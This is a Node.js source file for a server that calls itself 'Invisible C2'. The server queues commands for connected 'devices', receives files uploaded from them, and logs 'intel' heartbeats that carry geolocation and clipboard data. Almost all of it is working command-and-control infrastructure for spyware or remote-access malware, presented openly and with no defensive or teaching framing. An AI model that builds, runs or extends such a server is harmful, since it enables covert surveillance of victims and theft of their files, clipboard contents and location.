const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

app.use(cors());
app.use(express.json({ limit: '100mb' }));
app.use(express.static('public'));

// In-Memory Storage
const store = {
    devices: {},
    files: {}
};

if (!fs.existsSync('storage')) fs.mkdirSync('storage');

// API: Get Status (Now includes Intel)
app.get('/api/status', (req, res) => {
    res.json({ 
        devices: store.devices,
        files: store.files 
    });
});

// API: Upload File
app.post('/api/upload', (req, res) => {
    const { deviceId, fileName, data, mimeType } = req.body;
    if (!data) return res.status(400).json({ error: 'No data provided' });

    const base64Data = data.split(',')[1];
    const buffer = Buffer.from(base64Data, 'base64');
    const safeName = `${deviceId}_${Date.now()}_${fileName.replace(/[^a-zA-Z0-9.-]/g, '_')}`;
    const filePath = path.join('storage', safeName);
    
    fs.writeFileSync(filePath, buffer);
    
    store.files[safeName] = { 
        url: `/storage/${safeName}`, 
        deviceId, 
        originalName: fileName,
        mimeType,
        time: new Date().toISOString() 
    };
    
    console.log(`[C2] File Saved: ${fileName} from ${deviceId}`);
    res.json({ status: 'saved', url: `/storage/${safeName}` });
});

app.use('/storage', express.static('storage'));

// API: Send Command
app.post('/api/command', (req, res) => {
    const { deviceId, command, payload } = req.body;
    if (!store.devices[deviceId]) {
        store.devices[deviceId] = { commands: [], status: 'unknown', lastSeen: 'never' };
    }
    if (!store.devices[deviceId].commands) store.devices[deviceId].commands = [];
    store.devices[deviceId].commands.push({ command, payload });
    res.json({ status: 'queued', deviceId });
});

// WebSocket Connection
wss.on('connection', (ws, req) => {
    const url = new URL(req.url, `http://${req.headers.host}`);
    const deviceId = url.searchParams.get('id') || 'unknown';
    console.log(`[C2] Device Connected: ${deviceId}`);
    
    // Initialize Device Record
    store.devices[deviceId] = { 
        lastSeen: new Date().toISOString(), 
        status: 'online',
        commands: store.devices[deviceId]?.commands || [],
        intel: store.devices[deviceId]?.intel || {} // Preserve existing intel
    };

    // Send Pending Commands
    const pending = store.devices[deviceId].commands || [];
    pending.forEach(cmd => {
        if (ws.readyState === 1) {
            ws.send(JSON.stringify({ type: 'command', ...cmd }));
        }
    });
    store.devices[deviceId].commands = [];

    ws.on('message', (data) => {
        try {
            const msg = JSON.parse(data);
            
            if (msg.type === 'heartbeat') {
                store.devices[deviceId].lastSeen = new Date().toISOString();
                
                // *** NEW: Save the Intel Payload ***
                if (msg.payload) {
                    store.devices[deviceId].intel = msg.payload;
                    console.log(`[C2] Intel Updated for ${deviceId}: Geo=${msg.payload.geolocation ? 'Yes' : 'No'}, Clip=${msg.payload.clipboard ? 'Yes' : 'No'}`);
                }
            }
            else if (msg.type === 'file_list') {
                store.devices[deviceId].fileList = msg.payload;
            }
        } catch (e) {
            console.error('Invalid WS message', e);
        }
    });

    ws.on('close', () => {
        if (store.devices[deviceId]) {
            store.devices[deviceId].status = 'offline';
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Invisible C2 Running on ${PORT}`));
        
